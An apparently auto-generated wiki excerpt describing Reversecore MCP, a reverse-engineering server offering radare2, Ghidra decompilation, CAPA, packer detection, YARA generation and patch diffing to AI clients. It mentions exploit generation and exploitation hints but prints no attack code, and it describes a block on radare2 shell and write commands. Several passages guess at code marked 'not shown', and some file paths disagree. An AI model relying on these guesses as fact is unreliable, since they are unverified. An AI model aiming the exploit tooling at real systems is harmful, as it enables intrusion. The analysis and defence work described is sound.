        R --> R2(Binary Analysis);
        R --> R3(Ghidra Decompilation);
        R --> R4(ESIL Simulation);

        M[Malware Analysis] --> M1(Threat Detection);
        M --> M2(IOC Extraction);
        M --> M3(YARA Scanning);
        M --> M4(Exploit Generation);

        C[CVE Hunter] --> C1(Harness Synthesis);
        C --> C2(Hybrid Fuzzing);
        C --> C3(Crash Triaging);
        C --> C4(PoC Minimization);

        F[Forensics Tools] --> F1(Memory Analysis);
        F --> F2(Network Analysis);
        F --> F3(Disk Forensics);
        F --> F4(Artifact Correlation);

        D[Deobfuscation & Dynamic Analysis] --> D1(String Decryption);
        D --> D2(Dead Code Elimination);
        D --> D3(Sandbox Tracing);
        D --> D4(API Hooking);

        O[Common Tools] --> O1(File Operations);
        O --> O2(Case State Tracking);
        O --> O3(Analyst Handoffs);
        O --> O4(Meta-Tools);
    end

    style A fill:#f9f,stroke:#333,stroke-width:2px
    style R fill:#f9f,stroke:#333,stroke-width:2px
    style M fill:#f9f,stroke:#333,stroke-width:2px
    style C fill:#f9f,stroke:#333,stroke-width:2px
    style F fill:#f9f,stroke:#333,stroke-width:2px
    style D fill:#f9f,stroke:#333,stroke-width:2px
    style O fill:#f9f,stroke:#333,stroke-width:2px
```

---

# Page: Radare2 Integration — Sessions, Analysis, and Ghidra Decompilation

# Radare2 Integration — Sessions, Analysis, and Ghidra Decompilation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.ja.md](README.ja.md)
- [README.ko.md](README.ko.md)
- [README.zh-CN.md](README.zh-CN.md)
- [reversecore_mcp/core/command_spec.py](reversecore_mcp/core/command_spec.py)
- [reversecore_mcp/core/json_utils.py](reversecore_mcp/core/json_utils.py)
- [reversecore_mcp/core/result.py](reversecore_mcp/core/result.py)
- [reversecore_mcp/core/result_cache.py](reversecore_mcp/core/result_cache.py)
- [reversecore_mcp/core/security.py](reversecore_mcp/core/security.py)
- [reversecore_mcp/tools/analysis/static_analysis.py](reversecore_mcp/tools/analysis/static_analysis.py)
- [reversecore_mcp/tools/common/file_operations.py](reversecore_mcp/tools/common/file_operations.py)
- [reversecore_mcp/tools/malware/heap_exploit.py](reversecore_mcp/tools/malware/heap_exploit.py)
- [reversecore_mcp/tools/radare2/__init__.py](reversecore_mcp/tools/radare2/__init__.py)
- [reversecore_mcp/tools/radare2/r2_db.py](reversecore_mcp/tools/radare2/r2_db.py)
- [reversecore_mcp/tools/radare2/r2_esil_simulator.py](reversecore_mcp/tools/radare2/r2_esil_simulator.py)
- [reversecore_mcp/tools/radare2/r2_session.py](reversecore_mcp/tools/radare2/r2_session.py)
- [reversecore_mcp/tools/radare2/r2ghidra_tools.py](reversecore_mcp/tools/radare2/r2ghidra_tools.py)
- [reversecore_mcp/tools/radare2/radare2_mcp_tools.py](reversecore_mcp/tools/radare2/radare2_mcp_tools.py)
- [tests/unit/tools/malware/test_heap_exploit.py](tests/unit/tools/malware/test_heap_exploit.py)
- [tests/unit/tools/radare2/test_r2_esil_simulator.py](tests/unit/tools/radare2/test_r2_esil_simulator.py)
- [tests/unit/tools/radare2/test_r2_session.py](tests/unit/tools/radare2/test_r2_session.py)
- [tests/unit/tools/radare2/test_radare2_mcp_tools.py](tests/unit/tools/radare2/test_radare2_mcp_tools.py)

</details>



## Purpose and Scope

This page covers the Radare2 integration subsystem in the Reversecore MCP architecture. Implemented as a security-hardened port of `r2mcp` using the `FastMCP` framework, this module exposes full binary analysis capabilities, concurrent process management via `r2pipe`, embedded Ghidra decompilation through `r2ghidra`, ESIL (Evaluable Strings Intermediate Language) VM emulation, and persistent SQLite-backed annotation storage (`r2_db`).

Sources: `reversecore_mcp/tools/radare2/radare2_mcp_tools.py:1-70`, `reversecore_mcp/tools/radare2/r2_session.py:1-40`

---

## 1. Radare2ToolsPlugin and R2Session Lifecycle

The core plugin class `Radare2ToolsPlugin` inherits from the base `Plugin` class and acts as the registry for all Radare2-related tool operations (`reversecore_mcp/tools/radare2/radare2_mcp_tools.py:66-81`). It manages active analysis sessions using an internal dictionary `self._sessions` mapped by session IDs, coupled with file-path index tracking, per-session asynchronous locks (`asyncio.Lock`), and idle Time-To-Live (TTL) tracking via `self._session_last_used` (`reversecore_mcp/tools/radare2/radare2_mcp_tools.py:72-81`).

The `R2Session` class encapsulates an underlying `r2pipe` subprocess instance (`reversecore_mcp/tools/radare2/r2_session.py:1-50`). Because `r2pipe` performs blocking I/O over pipes, all command execution (`session.cmd`) and analysis routines (`session.analyze`) are offloaded to worker threads using `asyncio.to_thread` protected by concurrency locks (`reversecore_mcp/tools/radare2/radare2_mcp_tools.py:85-149`).

```mermaid
graph TD
    Client["AI Client / FastMCP Router"] -->|Calls Tool| Plugin[Radare2ToolsPlugin]
    Plugin -->|Manages| SessionMap["self._sessions (dict)"]
    Plugin -->|Synchronizes via| SessionLock["self._session_locks (asyncio.Lock)"]
    SessionLock -->|Wraps execution| R2S[R2Session]
    R2S -->|Spawns / Communicates| R2Pipe["r2pipe Subprocess"]
    
    style Plugin fill:#f9f,stroke:#333,stroke-width:2px
    style R2S fill:#f9f,stroke:#333,stroke-width:2px
    style R2Pipe fill:#f9f,stroke:#333,stroke-width:2px
```
*Diagram 1: Radare2 plugin and session management architecture mapping Natural Language tool requests to internal `Radare2ToolsPlugin` and `R2Session` code entities.*

Sources: `reversecore_mcp/tools/radare2/radare2_mcp_tools.py:66-165`, `reversecore_mcp/tools/radare2/r2_session.py:1-50`

---

## 2. r2pipe Process Management, Security, and Command Validation

To prevent command injection and ensure safe multi-tenant operation, raw commands passed to Radare2 sessions undergo stringent regex validation before evaluation (`reversecore_mcp/tools/radare2/r2_session.py:120-189`). 

The command validation layer relies on `CommandSpec` definitions (`reversecore_mcp/core/command_spec.py:22-37`) and `_validate_r2_command` (`reversecore_mcp/tools/radare2/r2_session.py:120-189`), which enforce the following security guarantees:
- **Read-Only Enforced**: Write commands (`w`, `wa`), system shells (`!`), and file-switching operators (`o`) are strictly blocked.
- **Operand Bounding**: Disassembly (`pd`), hexdump (`px`), and string extraction (`ps`) commands have bounded instruction and byte counts (e.g., max 512 instructions for `pd`, max 4096 bytes for `px`) (`reversecore_mcp/tools/radare2/r2_session.py:66-68`, `146-182`).
- **Output Truncation & Artifact Persistence**: If command output size exceeds `max_output_size`, the excessive bytes are persisted as an artifact via `persist_output_artifact`, and a truncation marker with retrieval instructions is returned to the agent (`reversecore_mcp/tools/radare2/radare2_mcp_tools.py:114-134`).

Sources: `reversecore_mcp/core/command_spec.py:1-60`, `reversecore_mcp/tools/radare2/r2_session.py:120-189`, `reversecore_mcp/tools/radare2/radare2_mcp_tools.py:85-137`

---

## 3. Core Radare2 Tool APIs

The plugin registers several MCP tools prefixed with `Radare2_` to mirror standard workflows:
- `Radare2_open_file`: Initializes an `R2Session` for a workspace-validated binary path, assigns a session ID, and loads it into the session pool.
- `Radare2_close_file`: Terminates the underlying `r2pipe` process and cleans up session state.
- `Radare2_analyze`: Triggers analysis levels (e.g., `aaa`, `aar`) in a worker thread (`reversecore_mcp/tools/radare2/radare2_mcp_tools.py:138-149`).
- `Radare2_run_command`: Executes a validated raw r2 query against the active session.
- `Radare2_disassemble_function` / `Radare2_decompile_function`: Extracts function disassembly and high-level pseudo-code representations with pagination and cursor support (`reversecore_mcp/tools/radare2/r2_session.py:45-56`).

Sources: `reversecore_mcp/tools/radare2/radare2_mcp_tools.py:1-165`, `reversecore_mcp/tools/radare2/r2_session.py:1-189`

---

## 4. r2ghidra Decompilation Integration

Decompilation is powered by the lightweight `r2ghidra` plugin, which embeds the Ghidra decompiler engine directly inside Radare2 via the `pdg` command (`reversecore_mcp/tools/radare2/r2ghidra_tools.py:1-118`). This design eliminates the requirement for a separate external JDK or standalone Ghidra installation.

```mermaid
graph TD
    AgentCall["r2_decompile()"] --> CheckCache["get_cached_decompile()"]
    CheckCache -->|Cache Miss| ExecR2["_r2_run() (pdg command)"]
    ExecR2 -->|Success| FormatOutput["Format Pseudo-C & Metadata"]
    FormatOutput --> CacheResult["cache_tool_result() / r2_db"]
    CheckCache -->|Cache Hit| ReturnCached["Return Cached Decompilation"]
    ExecR2 -->|Failure / Missing Plugin| Fallback["Fallback to radare2 pdc"]
    
    style AgentCall fill:#f9f,stroke:#333,stroke-width:2px
    style ExecR2 fill:#f9f,stroke:#333,stroke-width:2px
    style CacheResult fill:#f9f,stroke:#333,stroke-width:2px
```
*Diagram 2: Decompilation execution, fallback, and caching flow linking tool calls to `r2_decompile`, `_r2_run`, and `r2_db` caching layers.*

As shown in Diagram 2, `r2_decompile` integrates with `@cache_tool_result` and `r2_db` caching mechanisms to persist expensive decompilation outputs with a Time-To-Live of 86,400 seconds (`reversecore_mcp/tools/radare2/r2ghidra_tools.py:96-104`). If `r2ghidra` is unavailable, the system automatically falls back to Radare2's native `pdc` decompiler (`reversecore_mcp/tools/radare2/r2ghidra_tools.py:175-181`).

Sources: `reversecore_mcp/tools/radare2/r2ghidra_tools.py:1-150`, `reversecore_mcp/core/result_cache.py:18-124`

---

## 5. R2 ESIL Simulator and r2_db Annotation Storage

### R2 ESIL Simulator
The ESIL (Evaluable Strings Intermediate Language) simulator module (`reversecore_mcp/tools/radare2/r2_esil_simulator.py`) provides programmatic CPU emulation capabilities. It supports initializing the ESIL VM (`aei`), setting up stack memory (`aeim`), configuring program counters (`aeip`), stepping through instructions (`aes`), and inspecting register states (`ar`) (`reversecore_mcp/core/command_spec.py:138-168`).

### r2_db Annotation Storage
To persist reverse engineering metadata without relying on external heavyweight project formats, Reversecore MCP includes `r2_db` (`reversecore_mcp/tools/radare2/r2_db.py`). This SQLite persistence layer is stored at `R2GHIDRA_DB_PATH` (defaulting to `/app/workspace/.r2db`) and keyed on the SHA-256 hash of the binary file. 

The database schema (`_DDL`) maintains:
- `structures`: Custom C struct definitions recovered during analysis (`reversecore_mcp/tools/radare2/r2_db.py:57-64`).
- `bookmarks`: Address-specific comments and annotations (`reversecore_mcp/tools/radare2/r2_db.py:65-73`).
- `types`: Custom type definitions (`reversecore_mcp/tools/radare2/r2_db.py:74-81`).
- `analysis_cache`: Cached tool outputs and intermediate results (`reversecore_mcp/tools/radare2/r2_db.py:82-91`).
- `annotation_transfers`: Cross-binary annotation matching records (`reversecore_mcp/tools/radare2/r2_db.py:92-108`).

Sources: `reversecore_mcp/tools/radare2/r2_db.py:1-110`, `reversecore_mcp/tools/radare2/r2_esil_simulator.py:1-30`, `reversecore_mcp/core/command_spec.py:138-168`

---

# Page: Static Analysis Tools — LIEF, CAPA, Strings, Binwalk, DIE, and Signatures

# Static Analysis Tools — LIEF, CAPA, Strings, Binwalk, DIE, and Signatures

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [artifacts/benchmarks/benchmark_report.md](artifacts/benchmarks/benchmark_report.md)
- [artifacts/benchmarks/benchmark_summary.json](artifacts/benchmarks/benchmark_summary.json)
- [reversecore_mcp/core/next_tool_hints.py](reversecore_mcp/core/next_tool_hints.py)
- [reversecore_mcp/tools/analysis/__init__.py](reversecore_mcp/tools/analysis/__init__.py)
- [reversecore_mcp/tools/analysis/capa_tools.py](reversecore_mcp/tools/analysis/capa_tools.py)
- [reversecore_mcp/tools/analysis/die_tools/__init__.py](reversecore_mcp/tools/analysis/die_tools/__init__.py)
- [reversecore_mcp/tools/analysis/die_tools/overlay.py](reversecore_mcp/tools/analysis/die_tools/overlay.py)
- [reversecore_mcp/tools/analysis/die_tools/signatures.py](reversecore_mcp/tools/analysis/die_tools/signatures.py)
- [reversecore_mcp/tools/analysis/diff_tools.py](reversecore_mcp/tools/analysis/diff_tools.py)
- [reversecore_mcp/tools/analysis/lief_tools.py](reversecore_mcp/tools/analysis/lief_tools.py)
- [reversecore_mcp/tools/analysis/patch_vuln_inference.py](reversecore_mcp/tools/analysis/patch_vuln_inference.py)
- [reversecore_mcp/tools/analysis/signature_tools.py](reversecore_mcp/tools/analysis/signature_tools.py)
- [reversecore_mcp/tools/analysis/vt_lookup.py](reversecore_mcp/tools/analysis/vt_lookup.py)
- [reversecore_mcp/tools/malware/anti_analysis/__init__.py](reversecore_mcp/tools/malware/anti_analysis/__init__.py)
- [reversecore_mcp/tools/malware/anti_analysis/static_scanner.py](reversecore_mcp/tools/malware/anti_analysis/static_scanner.py)
- [reversecore_mcp/tools/radare2/r2_analysis.py](reversecore_mcp/tools/radare2/r2_analysis.py)
- [tests/unit/core/test_next_tool_hints.py](tests/unit/core/test_next_tool_hints.py)
- [tests/unit/tools/analysis/test_die_tools.py](tests/unit/tools/analysis/test_die_tools.py)
- [tests/unit/tools/analysis/test_lief_tools.py](tests/unit/tools/analysis/test_lief_tools.py)
- [tests/unit/tools/analysis/test_patch_vuln_inference.py](tests/unit/tools/analysis/test_patch_vuln_inference.py)
- [tests/unit/tools/malware/test_anti_analysis.py](tests/unit/tools/malware/test_anti_analysis.py)
- [tests/unit/tools/test_vt_lookup.py](tests/unit/tools/test_vt_lookup.py)

</details>



This page details the static analysis capabilities provided by the `AnalysisToolsPlugin` [reversecore_mcp/tools/analysis/__init__.py:49-50](). These tools are crucial for initial binary triage, deep inspection, and threat intelligence generation. They cover binary parsing, capability detection, string extraction, firmware analysis, packer/compiler identification, signature generation, binary diffing, and external threat intelligence lookups.

## AnalysisToolsPlugin Overview

The `AnalysisToolsPlugin` [reversecore_mcp/tools/analysis/__init__.py:49-50]() is responsible for registering a comprehensive suite of static analysis tools with the FastMCP server. It uses lazy loading for resource-intensive modules like LIEF to optimize startup performance and reduce dependency overhead [reversecore_mcp/tools/analysis/__init__.py:3-6]().

The plugin registers 38 analysis tools [reversecore_mcp/tools/analysis/__init__.py:166](), encompassing various functionalities from binary parsing to advanced vulnerability inference.

```mermaid
graph TD
    subgraph "Reversecore MCP Server"
        A[FastMCP Server] --> B(AnalysisToolsPlugin);
        B -- Registers --> C{LIEF Binary Parsing};
        B -- Registers --> D{CAPA Capability Detection};
        B -- Registers --> E{Strings Extraction};
        B -- Registers --> F{Binwalk Firmware Analysis};
        B -- Registers --> G{DIE Packer/Compiler ID};
        B -- Registers --> H{Signature Generation};
        B -- Registers --> I{Diff Tools};
        B -- Registers --> J{VirusTotal Lookup};
    end

    subgraph "Lazy Loaded Modules"
        C -- "lief_tools.py" --> LIEF_M[LIEF Module];
        D -- "capa_tools.py" --> CAPA_M[CAPA Module];
        G -- "die_tools.py" --> DIE_M[DIE Module];
        H -- "signature_tools.py" --> SIG_M[Signature Module];
        E -- "static_analysis.py" --> STR_M[Strings Module];
        F -- "static_analysis.py" --> BIN_M[Binwalk Module];
        I -- "diff_tools.py" --> DIFF_M[Diff Module];
        J -- "vt_lookup.py" --> VT_M[VirusTotal Module];
    end

    style B fill:#f9f,stroke:#333,stroke-width:2px
    style C fill:#bbf,stroke:#333,stroke-width:2px
    style D fill:#bbf,stroke:#333,stroke-width:2px
    style E fill:#bbf,stroke:#333,stroke-width:2px
    style F fill:#bbf,stroke:#333,stroke-width:2px
    style G fill:#bbf,stroke:#333,stroke-width:2px
    style H fill:#bbf,stroke:#333,stroke-width:2px
    style I fill:#bbf,stroke:#333,stroke-width:2px
    style J fill:#bbf,stroke:#333,stroke-width:2px
```
**Title: AnalysisToolsPlugin Architecture**

Sources:
- [reversecore_mcp/tools/analysis/__init__.py:3-6]()
- [reversecore_mcp/tools/analysis/__init__.py:49-50]()
- [reversecore_mcp/tools/analysis/__init__.py:166]()

## LIEF Binary Parsing

The `parse_binary_with_lief` tool [reversecore_mcp/tools/analysis/__init__.py:91]() leverages the LIEF (Library to Instrument Executable Formats) library to parse and extract detailed metadata from various executable formats, including PE, ELF, and Mach-O. This tool is critical for understanding the structure, imports, exports, sections, and security mitigations of a binary.

### Implementation Details

The core logic resides in `reversecore_mcp/tools/analysis/lief_tools.py`.
A `_LIEFResultCache` [reversecore_mcp/tools/analysis/lief_tools.py:28-59]() is used to store parsed LIEF metadata in a thread-safe LRU cache, preventing redundant parsing of the same binary.
LIEF parsing is performed in a dedicated `ProcessPoolExecutor` [reversecore_mcp/tools/analysis/lief_tools.py:62-72]() to isolate the main server process from potential crashes or memory leaks within the LIEF library, which is a C++ library with Python bindings. The pool is managed by `_get_lief_pool` [reversecore_mcp/tools/analysis/lief_tools.py:66-72]() and `_reset_lief_pool` [reversecore_mcp/tools/analysis/lief_tools.py:75-87](), and cleaned up on exit by `_cleanup_lief_pool` [reversecore_mcp/tools/analysis/lief_tools.py:89-92]().

Key extraction functions include:
- `_extract_sections` [reversecore_mcp/tools/analysis/lief_tools.py:94-151](): Extracts detailed information about binary sections, including name, virtual address, size, entropy, and permissions (writable/executable). It also identifies if a section name is standard for its format [reversecore_mcp/tools/analysis/lief_tools.py:134]().
- `_extract_mitigations` (not fully shown, but referenced in `test_lief_tools.py` [tests/unit/tools/analysis/test_lief_tools.py:98-100]()): Analyzes various security mitigations like NX (No-Execute), PIE (Position-Independent Executable), ASLR (Address Space Layout Randomization), Canary, and RELRO (Relocation Read-Only). This involves checking specific flags, imported symbols (e.g., `__stack_chk_fail` for Canary), and segment types (e.g., `GNU_RELRO` for RELRO) [tests/unit/tools/analysis/test_lief_tools.py:101-129]().
- `_check_dyn_flag` [reversecore_mcp/tools/analysis/lief_tools.py:154-192](): A helper to robustly check for dynamic flags, particularly for RELRO detection, handling different LIEF API versions and data types.

The `parse_binary_with_lief` function [reversecore_mcp/tools/analysis/__init__.py:91]() orchestrates these extractions and returns a `ToolResult` containing the parsed data.

```mermaid
graph TD
    A[User Request: parse_binary_with_lief(file_path)] --> B{Validate file_path};
    B -- Valid --> C{Check _lief_cache};
    C -- Cache Hit --> D[Return Cached Result];
    C -- Cache Miss --> E{Submit to _lief_pool};
    E --> F[ProcessPoolExecutor];
    F -- "Calls _parse_binary_in_process(file_path)" --> G{LIEF.parse(file_path)};
    G -- Parsed Binary Object --> H{_extract_sections};
    G -- Parsed Binary Object --> I{_extract_mitigations};
    G -- Parsed Binary Object --> J{_extract_imports_exports};
    G -- Parsed Binary Object --> K{_extract_headers_and_metadata};
    H & I & J & K --> L{Aggregate Data};
    L --> M[Cache Result];
    M --> N[Return ToolResult];

    subgraph "LIEF Tools Module"
        C -- "_lief_cache" --> Cache[LRU Cache];
        E -- "_get_lief_pool" --> Pool[Process Pool];
    end

    style A fill:#f9f,stroke:#333,stroke-width:2px
    style D fill:#bbf,stroke:#333,stroke-width:2px
    style N fill:#bbf,stroke:#333,stroke-width:2px
```
**Title: LIEF Binary Parsing Data Flow**

Sources:
- [reversecore_mcp/tools/analysis/__init__.py:91]()
- [reversecore_mcp/tools/analysis/lief_tools.py:28-59]()
- [reversecore_mcp/tools/analysis/lief_tools.py:62-72]()
- [reversecore_mcp/tools/analysis/lief_tools.py:75-87]()
- [reversecore_mcp/tools/analysis/lief_tools.py:89-92]()
- [reversecore_mcp/tools/analysis/lief_tools.py:94-151]()
- [reversecore_mcp/tools/analysis/lief_tools.py:134]()
- [reversecore_mcp/tools/analysis/lief_tools.py:154-192]()
- [tests/unit/tools/analysis/test_lief_tools.py:98-100]()
- [tests/unit/tools/analysis/test_lief_tools.py:101-129]()

## CAPA Capability Detection

The `run_capa` tool [reversecore_mcp/tools/analysis/__init__.py:72]() integrates Mandiant's CAPA framework to identify capabilities in executable files. This provides high-level behavioral information, such as "encrypt data using AES" or "delete files" [reversecore_mcp/tools/analysis/capa_tools.py:3-6]().

### Implementation Details

The `run_capa` function [reversecore_mcp/tools/analysis/capa_tools.py:43-58]() validates the input `file_path` and `output_format`. It checks for the availability of the `capa` library [reversecore_mcp/tools/analysis/capa_tools.py:32-39]() and returns a `CAPA_NOT_INSTALLED` error if missing [reversecore_mcp/tools/analysis/capa_tools.py:104-112]().

If CAPA is available, it loads default CAPA rules [reversecore_mcp/tools/analysis/capa_tools.py:120-125]() and uses `capa.loader.get_extractor` [reversecore_mcp/tools/analysis/capa_tools.py:134-141]() with the `vivisect` backend to analyze the binary. The capability detection itself is performed asynchronously using `asyncio.to_thread(capa.main.find_capabilities, ...)` [reversecore_mcp/tools/analysis/capa_tools.py:149-151]() to prevent blocking the event loop.

Results are formatted into a structured dictionary, including capabilities, MITRE ATT&CK mappings, and MBC (Malware Behavior Catalog) mappings, depending on the requested `output_format` (summary, detailed, or JSON) [reversecore_mcp/tools/analysis/capa_tools.py:155-185]().

A `run_capa_quick` tool [reversecore_mcp/tools/analysis/__init__.py:73]() is also available for faster, less detailed analysis.

Sources:
- [reversecore_mcp/tools/analysis/__init__.py:72]()
- [reversecore_mcp/tools/analysis/__init__.py:73]()
- [reversecore_mcp/tools/analysis/capa_tools.py:3-6]()
- [reversecore_mcp/tools/analysis/capa_tools.py:32-39]()
- [reversecore_mcp/tools/analysis/capa_tools.py:43-58]()
- [reversecore_mcp/tools/analysis/capa_tools.py:104-112]()
- [reversecore_mcp/tools/analysis/capa_tools.py:120-125]()
- [reversecore_mcp/tools/analysis/capa_tools.py:134-141]()
- [reversecore_mcp/tools/analysis/capa_tools.py:149-151]()
- [reversecore_mcp/tools/analysis/capa_tools.py:155-185]()

## Strings Extraction

The `run_strings` tool [reversecore_mcp/tools/analysis/__init__.py:109]() extracts printable strings from a binary file. This is a fundamental step in static analysis, often revealing important clues about a binary's functionality, configuration, or embedded data.

### Implementation Details

The `run_strings` function (defined in `reversecore_mcp/tools/analysis/static_analysis.py`, but not shown in provided content) likely wraps a call to the `strings` utility or implements similar logic in Python. It would typically involve reading the binary file and searching for sequences of printable characters, often with a minimum length requirement.

The `verify_string_references` tool [reversecore_mcp/tools/analysis/__init__.py:112]() can be used to further analyze extracted strings, potentially by checking if they are referenced within the binary's code sections, adding context and reducing false positives.

Sources:
- [reversecore_mcp/tools/analysis/__init__.py:109]()
- [reversecore_mcp/tools/analysis/__init__.py:112]()

## Binwalk Firmware Analysis

The `run_binwalk` and `run_binwalk_extract` tools [reversecore_mcp/tools/analysis/__init__.py:107-108]() integrate the Binwalk utility for identifying embedded files and executable code within binary images, commonly used for firmware analysis.

### Implementation Details

These tools (defined in `reversecore_mcp/tools/analysis/static_analysis.py`, but not shown in provided content) would execute the `binwalk` command-line utility as a subprocess.
- `run_binwalk` would typically run `binwalk -y -M <file_path>` to perform a deep scan and display identified file systems, executables, and other embedded data.
- `run_binwalk_extract` would likely run `binwalk -e <file_path>` to extract these embedded components to a temporary directory within the workspace, allowing for further analysis of the extracted files.

Sources:
- [reversecore_mcp/tools/analysis/__init__.py:107-108]()

## Detect It Easy (DIE) Packer/Compiler Identification

The `detect_packer` and `detect_packer_deep` tools [reversecore_mcp/tools/analysis/__init__.py:143-144]() utilize heuristics and signatures to identify packers, cryptors, and compilers used in a binary. This is crucial for malware analysis, as packed binaries often hide their true functionality.

### Implementation Details

The `die_tools` module [reversecore_mcp/tools/analysis/__init__.py:40]() contains the core logic.
- **Entropy Analysis**: `calculate_shannon_entropy` [tests/unit/tools/analysis/test_die_tools.py:51-52]() computes the Shannon entropy of byte sequences, which is a strong indicator of packing or encryption (high entropy values, typically > 7.0) [tests/unit/tools/analysis/test_die_tools.py:83-84](). `get_entropy_category` [tests/unit/tools/analysis/test_die_tools.py:77-84]() categorizes entropy into "low", "normal", "compressed", or "packed_or_encrypted". `calculate_block_entropy` [tests/unit/tools/analysis/test_die_tools.py:87-101]() can analyze entropy in blocks, revealing packed regions within a file.
- **Section Anomaly Detection**: `detect_section_anomalies` [tests/unit/tools/analysis/test_die_tools.py:119-120]() identifies suspicious section characteristics, such as:
    - Writable and executable sections (W+X) [tests/unit/tools/analysis/test_die_tools.py:123-136]().
    - Sections with zero raw size but non-zero virtual size [tests/unit/tools/analysis/test_die_tools.py:138-151]().
    - Known packer section names (e.g., `.vmp0`, `.upx0`) [tests/unit/tools/analysis/test_die_tools.py:153-165]().
    - Entry point residing in the last section or a high-entropy section [tests/unit/tools/analysis/test_die_tools.py:167-186]().
- **Overlay Inspection**: `inspect_binary_overlay` [reversecore_mcp/tools/analysis/die_tools.py:23]() checks for data appended after the last section, which is common in self-extracting archives or some packers.
- **LIEF Integration**: `_analyze_binary_with_lief` [reversecore_mcp/tools/analysis/die_tools.py:12]() is used to parse binary structures and extract section information for anomaly detection.
- **Pure Python Fallbacks**: `_pure_python_pe_fallback`, `_pure_python_elf_fallback`, and `_pure_python_header_fallback` [reversecore_mcp/tools/analysis/die_tools.py:13-15]() provide basic parsing capabilities if LIEF is unavailable or fails.
- **Packing Heuristic Score**: `compute_packing_heuristic_score` [reversecore_mcp/tools/analysis/die_tools.py:21]() aggregates findings from entropy, section anomalies, and overlay inspection to provide a confidence score for packing.
- **DIE_CLI Integration**: `_run_diec_cli_if_available` [reversecore_mcp/tools/analysis/die_tools.py:16]() attempts to execute the external `diec` command-line tool for more robust detection if it's installed.

The `detect_packer_deep` tool performs a more exhaustive analysis, potentially including more aggressive entropy scanning or signature matching.

Sources:
- [reversecore_mcp/tools/analysis/__init__.py:40]()
- [reversecore_mcp/tools/analysis/__init__.py:143-144]()
- [reversecore_mcp/tools/analysis/die_tools.py:12]()
- [reversecore_mcp/tools/analysis/die_tools.py:13-15]()
- [reversecore_mcp/tools/analysis/die_tools.py:16]()
- [reversecore_mcp/tools/analysis/die_tools.py:21]()
- [reversecore_mcp/tools/analysis/die_tools.py:23]()
- [tests/unit/tools/analysis/test_die_tools.py:51-52]()
- [tests/unit/tools/analysis/test_die_tools.py:77-84]()
- [tests/unit/tools/analysis/test_die_tools.py:83-84]()
- [tests/unit/tools/analysis/test_die_tools.py:87-101]()
- [tests/unit/tools/analysis/test_die_tools.py:119-120]()
- [tests/unit/tools/analysis/test_die_tools.py:123-136]()
- [tests/unit/tools/analysis/test_die_tools.py:138-151]()
- [tests/unit/tools/analysis/test_die_tools.py:153-165]()
- [tests/unit/tools/analysis/test_die_tools.py:167-186]()

## Signature Generation

The `generate_signature`, `generate_yara_rule`, and `generate_enhanced_yara_rule` tools [reversecore_mcp/tools/analysis/__init__.py:134-136]() are used to create YARA rules from binary content, facilitating automated threat detection.

### Implementation Details

The `signature_tools.py` module [reversecore_mcp/tools/analysis/__init__.py:42]() provides the implementation.
- `generate_signature` [reversecore_mcp/tools/analysis/signature_tools.py:104-109]() extracts a sequence of bytes from a specified `address` and `length` in a binary using Radare2's `p8` command [reversecore_mcp/tools/analysis/signature_tools.py:158-160](). It then formats these bytes into a YARA rule. The tool attempts to mask variable values (e.g., addresses, offsets) to create more flexible signatures [reversecore_mcp/tools/analysis/signature_tools.py:114-116]().
- `_validate_address_or_fail` [reversecore_mcp/tools/analysis/signature_tools.py:47-66]() ensures the provided address is valid.
- `_format_hex_bytes` [reversecore_mcp/tools/analysis/signature_tools.py:68-82]() efficiently formats hex strings for YARA rules.
- `_sanitize_filename_for_rule` [reversecore_mcp/tools/analysis/signature_tools.py:84-98]() creates a safe YARA rule name from the input file path.
- The tool uses `_execute_r2_command` [reversecore_mcp/tools/analysis/signature_tools.py:171-177]() from `r2_helpers` to interact with Radare2.
- `generate_yara_rule` and `generate_enhanced_yara_rule` (not fully shown) likely build upon `generate_signature` by adding more advanced features, such as string extraction, import/export matching, or more sophisticated masking techniques to create robust YARA rules. `generate_enhanced_yara_rule` might incorporate insights from other analysis tools (e.g., CAPA findings, LIEF metadata) to enrich the rule.

Sources:
- [reversecore_mcp/tools/analysis/__init__.py:42]()
- [reversecore_mcp/tools/analysis/__init__.py:134-136]()
- [reversecore_mcp/tools/analysis/signature_tools.py:47-66]()
- [reversecore_mcp/tools/analysis/signature_tools.py:68-82]()
- [reversecore_mcp/tools/analysis/signature_tools.py:84-98]()
- [reversecore_mcp/tools/analysis/signature_tools.py:104-109]()
- [reversecore_mcp/tools/analysis/signature_tools.py:114-116]()
- [reversecore_mcp/tools/analysis/signature_tools.py:158-160]()
- [reversecore_mcp/tools/analysis/signature_tools.py:171-177]()

## Diff Tools

The `diff_binaries`, `analyze_variant_changes`, `match_libraries`, and `patch_diff_1day` tools [reversecore_mcp/tools/analysis/__init__.py:129-132]() provide capabilities for comparing binaries, identifying changes, and inferring the nature of security patches.

### Implementation Details

The `diff_tools.py` module (not fully shown) would implement the core binary diffing logic, likely using external tools like `bindiff` or `diaphora`, or custom Radare2-based diffing.

A notable tool in this category is `analyze_patch_diff_auto` [reversecore_mcp/tools/analysis/__init__.py:154](), which is designed for automated vulnerability inference from binary patches.
- It uses a database of `SECURITY_PATCH_PATTERNS` [reversecore_mcp/tools/analysis/patch_vuln_inference.py:61]() to recognize common security fixes. Each `PatchPattern` [reversecore_mcp/tools/analysis/patch_vuln_inference.py:48-56]() defines a name, description, vulnerability class (CWE), severity, indicators (strings to look for in diff output), and confidence [tests/unit/tools/analysis/test_patch_vuln_inference.py:27-35]().
- Examples of patterns include `bounds_check_added` (CWE-120) [reversecore_mcp/tools/analysis/patch_vuln_inference.py:62-81](), `safe_api_migration` (CWE-120) [reversecore_mcp/tools/analysis/patch_vuln_inference.py:83-101](), `null_check_added` (CWE-476) [reversecore_mcp/tools/analysis/patch_vuln_inference.py:103-110](), and `command_injection_fix` (CWE-78) [reversecore_mcp/tools/analysis/patch_vuln_inference.py:132-150]().
- The `_match_patterns` function [tests/unit/tools/analysis/test_patch_vuln_inference.py:48-50]() analyzes the diff output (e.g., from `explain_patch` [reversecore_mcp/tools/analysis/patch_vuln_inference.py:36]()) and structural changes (function size delta, basic block delta) to identify matching patterns [tests/unit/tools/analysis/test_patch_vuln_inference.py:81-105]().
- `_get_exploitation_hint` [tests/unit/tools/analysis/test_patch_vuln_inference.py:107-110]() provides context-specific exploitation advice based on the inferred vulnerability.
- The tool can determine if binaries are `IDENTICAL` [tests/unit/tools/analysis/test_patch_vuln_inference.py:166-167]() or if a `SECURITY_PATCH` [tests/unit/tools/analysis/test_patch_vuln_inference.py:170-173]() has been applied.

